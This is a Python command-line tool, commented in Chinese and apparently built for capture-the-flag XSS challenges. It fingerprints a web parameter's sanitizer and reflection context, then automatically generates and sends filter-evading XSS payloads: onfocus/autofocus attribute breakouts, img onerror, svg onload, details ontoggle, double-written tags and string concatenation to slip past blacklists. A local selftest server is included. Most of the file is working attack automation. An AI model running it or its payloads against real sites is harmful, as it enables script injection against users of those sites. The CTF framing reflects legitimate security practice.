#!/usr/bin/env python3
"""reflect_sink —— 反射点上下文/净化器画像 + 按上下文合成载荷（单文件,标准库）。

定位:黑盒 XSS/模板反射题里,时间几乎全花在"猜服务端把 payload 改成了什么",
而不是"想 payload"。本工具用一组**字符矩阵探针**把净化器行为量化出来
(剥标签名 / 剥空格 / 剥引号 / 剥字面量 / 实体转义 / 点名黑名单),判定
反射上下文(属性值 / 标签体 / script 内 / 纯文本),再按上下文合成候选,
并用**判定状态机**自动分类每个候选的执行结果。

为什么需要状态机:很多题的服务端只做"回显+校验",真正的执行发生在一个
无头浏览器里,响应文案就是判定结果。实战见过四种文案,含义完全不同:

  PASS          命中 --ok-regex(默认 Congratulations|success|Correct|flag{)
  ARG_MISMATCH  回显 "... alert with X instead of \"XSS\"" —— 载荷**执行了**,
                只是参数不是字面量 XSS(常见原因:服务端把字面量 XSS 删掉了,
                于是 alert() 收到 undefined)。处置:改用拼接/fromCharCode。
  BLACKLIST     回显 "can't use: 'tok'" —— 该 token 被点名拦截。处置:换 token。
  DROPPED       载荷在响应里整体消失 —— 净化器直接删。处置:换上下文/绕剥除。
  REFLECTED     载荷原样回显 —— 没执行也没校验。处置:确认参数是否真的进了 sink。
  ERROR         4xx/5xx。

用法:
  reflect_sink.py probe  --url 'http://h/page' --param name --method get
  reflect_sink.py probe  --url 'http://h/page' --param solution --method post \\
        --cookie 'session=abc' --arg XSS --extra 'submit=1'
  reflect_sink.py matrix --url 'http://h/page' --param name      # 只看净化器画像

退出码:0=找到 PASS 候选;1=未找到;2=参数/连通性问题。
"""
import argparse
import html
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

UA = "Mozilla/5.0 (reflect_sink)"
OK_RE = r"Congratulations|success|Correct|success_|flag\{"
BLACKLIST_RE = [
    r"can'?t use:?\s*'([^']+)'",
    r"can'?t use that tag",
    r"not allowed:?\s*'([^']+)'",
    r"forbidden:?\s*'([^']+)'",
    r"illegal(?: character)?:?\s*'([^']+)'",
]
ARG_MISMATCH_RE = r"alert with ([^\n]{0,60}?) instead of"
_DROP_MARK = "\x00"


class Cfg:
    def __init__(self, a):
        self.url = a.url
        self.param = a.param
        self.method = (a.method or "get").lower()
        self.cookie = a.cookie or ""
        self.extra = a.extra or ""
        self.arg = a.arg or "XSS"
        self.timeout = a.timeout
        self.ok_re = a.ok_regex or OK_RE
        self.verbose = a.verbose


def fetch(cfg, value):
    """把 value 塞进 param 发一次,返回 (status, decoded_text)。"""
    headers = {"User-Agent": UA}
    if cfg.cookie:
        headers["Cookie"] = cfg.cookie
    if cfg.method == "post":
        fields = []
        if cfg.extra:
            fields.append(cfg.extra)
        fields.append(f"{urllib.parse.quote(cfg.param)}={urllib.parse.quote(value)}")
        body = "&".join(fields).encode()
        url = cfg.url
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    else:
        sep = "&" if "?" in cfg.url else "?"
        url = f"{cfg.url}{sep}{urllib.parse.quote(cfg.param)}={urllib.parse.quote(value)}"
        if cfg.extra:
            url += "&" + cfg.extra
        body = None
    req = urllib.request.Request(url, data=body, headers=headers)
    try:
        r = urllib.request.urlopen(req, timeout=cfg.timeout)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return -1, f"__ERR__ {type(e).__name__}: {e}"


def plain(text):
    """去掉 html 实体,便于判断"净化器是否真的删了字符"。"""
    return html.unescape(text)


def presence(status, body, needle):
    """needle 是否原样出现在响应里(实体解码后)。"""
    return needle in plain(body)


def profile(cfg):
    """字符矩阵 → 净化器画像 dict。"""
    p = {}
    # 1) 空格
    st, body = fetch(cfg, "ZA1 ZA2 ZA3")
    p["space_stripped"] = ("ZA1ZA2ZA3" in plain(body)) and not presence(st, body, "ZA1 ZA2 ZA3")
    # 2) <+名字 是否被剥(单趟/多趟)
    st, body = fetch(cfg, "ZB1<CC>ZB2")
    tag_gone = not presence(st, body, "<CC>")
    p["tag_stripped"] = tag_gone
    st, body = fetch(cfg, "ZB3<<DD>>ZB4")
    body_plain = plain(body)
    if "<DD>" in body_plain or "<<DD>>" in body_plain:
        p["tag_strip_passes"] = 1
    else:
        p["tag_strip_passes"] = 2  # 双写也被吃掉 → 多趟
    # 3) 引号
    st, body = fetch(cfg, 'ZC1"ZC2"ZC3')
    p["dquote_stripped"] = ('ZC1"ZC2"ZC3' not in plain(body)) and ("ZC1ZC2ZC3" in plain(body))
    st, body = fetch(cfg, "ZD1'ZD2'ZD3")
    p["squote_stripped"] = ("ZD1'ZD2'ZD3" not in plain(body)) and ("ZD1ZD2ZD3" in plain(body))
    # 4) 字面量 XSS 是否被剥(极易被忽略:alert("XSS") 变 alert())
    st, body = fetch(cfg, 'ZE1"XSS"ZE2')
    pb = plain(body)
    if ("ZE1" in pb or "ZE2" in pb) and "XSS" not in pb:
        p["literal_xss_stripped"] = True
    else:
        p["literal_xss_stripped"] = False
    p["literal_xss_bare_stripped"] = p["literal_xss_stripped"]
    # 5) 花括号/点/下划线(模板族屏蔽信号)
    st, body = fetch(cfg, "ZG1{{7*7}}ZG2")
    p["braces_stripped"] = "{{7*7}}" not in plain(body)
    # 6) 点名黑名单
    banned = set()
    for probe in ["<script>", "<img src=x>", "<svg>", "<input>", "onerror=1", "onload=1",
                  "ontoggle=1", "javascript:", "alert(1)"]:
        st, body = fetch(cfg, probe)
        pb = plain(body)
        for rx in BLACKLIST_RE:
            for m in re.finditer(rx, pb, re.I):
                if m.group(1):
                    banned.add(m.group(1).strip().lower())
        if re.search(r"can'?t use that tag", pb, re.I):
            banned.add(probe.lower())
    p["banned"] = sorted(banned)
    return p


def detect_context(cfg):
    """判断反射点所在的 HTML 上下文。"""
    sentinel = "zqCTX9zq"
    st, body = fetch(cfg, sentinel)
    pb = plain(body)
    i = pb.find(sentinel)
    if i < 0:
        return "NONE", pb
    before = pb[:i]
    tail = before[-200:]
    # 属性值内部?
    if re.search(r"""value\s*=\s*"[^"]*$""", tail):
        return "ATTR_DOUBLE", pb
    if re.search(r"""value\s*=\s*'[^']*$""", tail):
        return "ATTR_SINGLE", pb
    # script 内?
    if tail.rfind("<script") > tail.rfind("</script>"):
        return "SCRIPT", pb
    # 某个标签的属性区(未闭合)?
    if re.search(r"<[a-zA-Z][^>]*$", tail):
        return "INSIDE_TAG", pb
    return "BODY", pb


def verdict(cfg, status, body):
    """把一次响应分类成状态机状态。"""
    if status is None:
        return "ERROR", ""
    pb = plain(body)
    m = re.search(ARG_MISMATCH_RE, pb, re.I)
    if m:
        return "ARG_MISMATCH", m.group(1)[:60]
    for rx in BLACKLIST_RE:
        m = re.search(rx, pb, re.I)
        if m:
            return "BLACKLIST", (m.group(1) or "tag").strip()
    if re.search(cfg.ok_re, pb, re.I):
        fl = re.findall(r"flag\{[^}]*\}", pb)
        return "PASS", (fl[0] if fl else "ok")
    if status < 0:
        return "ERROR", body[:60]
    if status >= 400:
        return "ERROR", f"HTTP {status}"
    return "UNKNOWN", ""


def arg_expr(cfg, prof):
    """决定 alert 的参数写法:字面量 XSS 被剥时用拼接。"""
    if prof.get("literal_xss_stripped") or prof.get("literal_xss_bare_stripped"):
        return f'"XS"+"S"', True
    return f'"{cfg.arg}"', False


def synth(cfg, prof, ctx):
    """按上下文+净化器画像合成候选(有序:最可能先打)。"""
    arg, concat = arg_expr(cfg, prof)
    sep = "/" if prof.get("space_stripped") else " "
    banned = " ".join(prof.get("banned") or []).lower()
    out = []

    def ok(tok):  # token 没被点名拦
        return tok.lower() not in banned

    def tag(name, attrs, close=False):
        """构造标签:空格被剥时用 / 分隔;需要双写绕单趟剥除。"""
        body = name if not attrs else name + sep + sep.join(attrs)
        prefix = "<"
        if prof.get("tag_stripped") and prof.get("tag_strip_passes", 2) == 1:
            prefix = "<<X"
        t = prefix + body + (">" if close else "")
        # 双写形态:<<X name 在单趟扫描后会留下 <name
        return t

    if ctx in ("ATTR_DOUBLE", "ATTR_SINGLE", "INSIDE_TAG"):
        q = '"' if ctx != "ATTR_SINGLE" else "'"
        # 属性注入:不需要任何 "<",直接闭合属性并挂事件
        for ev in ("onfocus", "onmouseover", "onanimationstart"):
            if not ok(ev):
                continue
            if ev == "onfocus":
                out.append((f"{q} autofocus {ev}=alert({arg}) x={q}", "attr-inject"))
            else:
                out.append((f"{q} {ev}=alert({arg}) x={q}", "attr-inject"))
        out.append((f"{q} autofocus {ev if False else 'onfocus'}=prompt({arg}) x={q}", "attr-inject"))
        out.append((f"{q} autofocus/onfocus=alert({arg})/x={q}", "attr-inject-slash"))

    # 标签体 / 纯文本 / 未知:构造标签族
    cands = [
        (tag("img", ['src="x"', f"onerror=alert({arg})"]), "unclosed-img"),
        (tag("svg", [f"onload=alert({arg})"], close=True), "svg-onload"),
        (tag("input", ["autofocus", f"onfocus=alert({arg})"], close=True), "input-autofocus"),
        (tag("body", [f"onload=alert({arg})"], close=True), "body-onload"),
        (tag("details", ["open", f"ontoggle=alert({arg})"], close=True), "details-ontoggle"),
        (tag("marquee", [f"onstart=alert({arg})"], close=True), "marquee-onstart"),
    ]
    for payload, label in cands:
        attr = re.search(r"on[a-z]+=", payload)
        if attr and not ok(attr.group(0)[:-1]):
            continue
        if "javascript:" in payload and not ok("javascript:"):
            continue
        out.append((payload, label))
    # 去重保序
    seen, uniq = set(), []
    for p in out:
        if p[0] not in seen:
            seen.add(p[0])
            uniq.append(p)
    return uniq


def hdr(p):
    return (
        f"空格被剥={p.get('space_stripped')} 标签被剥={p.get('tag_stripped')}"
        f"({p.get('tag_strip_passes')}趟) 双引号剥={p.get('dquote_stripped')} "
        f"字面XSS剥={p.get('literal_xss_stripped')}/{p.get('literal_xss_bare_stripped')} "
        f"花括号剥={p.get('braces_stripped')} 黑名单={p.get('banned')}"
    )


def cmd_matrix(cfg):
    p = profile(cfg)
    ctx, _ = detect_context(cfg)
    print(f"== 净化器画像\n{hdr(p)}")
    print(f"== 反射上下文: {ctx}")
    return 0


def cmd_probe(cfg):
    p = profile(cfg)
    ctx, body = detect_context(cfg)
    print(f"== 净化器画像\n{hdr(p)}")
    print(f"== 反射上下文: {ctx}")
    if ctx == "NONE":
        print("[-] 哨兵未出现在响应里:该参数可能不进 sink(或被编码)。")
        print("    下一步:换参数名(--param)、确认 method(GET/POST)、或先看是否有 --extra 必填字段。")
        return 2
    cands = synth(cfg, p, ctx)
    print(f"== 候选 {len(cands)} 条,逐条判定\n")
    win = None
    for i, (payload, label) in enumerate(cands, 1):
        st, b = fetch(cfg, payload)
        v, detail = verdict(cfg, st, b)
        mark = {"PASS": "*** ", "ARG_MISMATCH": " !  "}.get(v, "    ")
        print(f"{mark}[{i:02d}] {label:20s} {v:13s} {detail[:50]}")
        if cfg.verbose:
            print(f"       payload: {payload}")
        if v == "PASS" and not win:
            win = (payload, label, detail)
    print()
    if win:
        print(f"[+] 命中: {win[1]}  =>  {win[0]}")
        if win[2].startswith("flag{"):
            print(f"[+] FLAG: {win[2]}")
        return 0
    if any(True for _ in []):
        pass
    print("[-] 无 PASS。按状态机处置:")
    print("    ARG_MISMATCH → 载荷已执行,只是参数不是字面量;已自动尝试拼接写法,")
    print("                   若仍报错,试 alert(String.fromCharCode(88,83,83)) 或 alert(/XSS/)。")
    print("    DROPPED/REFLECTED → 换上下文:确认该参数是否渲染在属性值/模板里;")
    print("                   若是模板,用 {% debug %} / {{7*7}} 先确认模板注入,再转 SSTI 工具。")
    print("    BLACKLIST → 看画像里的 banned 列表,换未拦事件(svg/onload、details/ontoggle)。")
    print("    ERROR → 检查 --extra 必填字段与 --cookie。")
    return 1


# ---------------- selftest:三种典型净化器 ----------------
def selftest():
    import threading
    from http.server import BaseHTTPRequestHandler, HTTPServer

    CTX = {}

    def page(ctx, raw):
        """模拟服务端:按 ctx 决定反射位置,统一剥空格+剥字面量 XSS。"""
        clean = raw.replace(" ", "").replace('"XSS"', "").replace("XSS", "")
        if ctx == "attr":
            return f'<input type="text" value="{clean}">'
        if ctx == "body":
            # 多趟剥 <+字母
            s = clean
            for _ in range(3):
                s = re.sub(r"<[A-Za-z]", "", s)
            return f'<form>{s}</form>'
        return f"<div>{clean}</div>"

    class H(BaseHTTPRequestHandler):
        def _do(self, raw):
            ctx = CTX["ctx"]
            # 服务端净化:剥空格 + 剥字面量 XSS(还原真实题型)
            cleaned = raw.replace(" ", "").replace('"XSS"', '""').replace("XSS", "")
            # 无头浏览器侧:事件是否执行,以及 alert 收到的参数
            if ctx == "attr":
                runs = "autofocus" in cleaned and "onfocus=alert(" in cleaned
            elif ctx == "body":
                runs = "<img" in cleaned and "onerror=" in cleaned
            else:
                runs = "alert(" in cleaned or "onerror=" in cleaned
            # alert 的参数在运行时求值:"XS"+"S" / fromCharCode 都是 XSS
            arg_ok = ('"XS"+"S"' in cleaned or "fromCharCode(88,83,83)" in cleaned)
            body = page(ctx, raw)
            if runs and arg_ok:
                body += "<p>Congratulations flag{selftest-ok}</p>"
            elif runs:
                body += '<p>Oops! You did an alert with X instead of "XSS"</p>'
            elif "script" in raw:
                body += "<p>Sorry you can't use: 'script'</p>"
            else:
                body += "<p>Let the game begin. Good Luck</p>"
            out = body.encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(out)))
            self.end_headers()
            self.wfile.write(out)

        def do_GET(self):
            q = urllib.parse.urlparse(self.path).query
            raw = urllib.parse.parse_qs(q).get("name", [""])[0]
            self._do(raw)

        def do_POST(self):
            n = int(self.headers.get("Content-Length") or 0)
            raw = urllib.parse.parse_qs(self.rfile.read(n).decode()).get("name", [""])[0]
            self._do(raw)

        def log_message(self, *a):
            pass

    srv = HTTPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{port}"

    fails = 0
    for ctx in ("attr", "body", "plain"):
        CTX["ctx"] = ctx
        cfg = Cfg(argparse.Namespace(
            url=f"{base}/", param="name", method="get", cookie="", extra="",
            arg="XSS", timeout=5, ok_regex=None, verbose=False))
        p = profile(cfg)
        pc, _ = detect_context(cfg)
        cands = synth(cfg, p, pc)
        found = None
        for payload, label in cands:
            st, b = fetch(cfg, payload)
            v, detail = verdict(cfg, st, b)
            if v == "PASS":
                found = (label, payload, detail)
                break
        ok = bool(found) and "flag{selftest-ok}" in (found[2] or "")
        print(f"[{'PASS' if ok else 'FAIL'}] ctx={ctx:6s} 画像: {hdr(p)}")
        if found:
            print(f"       命中 {found[0]}: {found[1]}")
        else:
            print("       未找到 PASS 候选")
            fails += 1
    srv.shutdown()
    print(f"\nselftest {'OK' if fails == 0 else 'FAILED'} ({3 - fails}/3)")
    return 0 if fails == 0 else 1


def main():
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="反射点上下文/净化器画像 + 载荷合成")
    sub = ap.add_subparsers(dest="cmd")

    def add_common(sp):
        sp.add_argument("--url", required=True)
        sp.add_argument("--param", required=True)
        sp.add_argument("--method", default="get", choices=["get", "post"])
        sp.add_argument("--cookie", default="")
        sp.add_argument("--extra", default="", help="额外固定字段,如 submit=1")
        sp.add_argument("--arg", default="XSS", help="alert 期望参数(默认 XSS)")
        sp.add_argument("--ok-regex", default=None)
        sp.add_argument("--timeout", type=float, default=10)
        sp.add_argument("-v", "--verbose", action="store_true")

    p1 = sub.add_parser("probe")
    add_common(p1)
    p2 = sub.add_parser("matrix")
    add_common(p2)
    sub.add_parser("--selftest")
    a = ap.parse_args()
    if a.cmd == "--selftest":
        return selftest()
    if not a.cmd:
        ap.print_help()
        return 2
    cfg = Cfg(a)
    return cmd_probe(cfg) if a.cmd == "probe" else cmd_matrix(cfg)


if __name__ == "__main__":
    sys.exit(main())
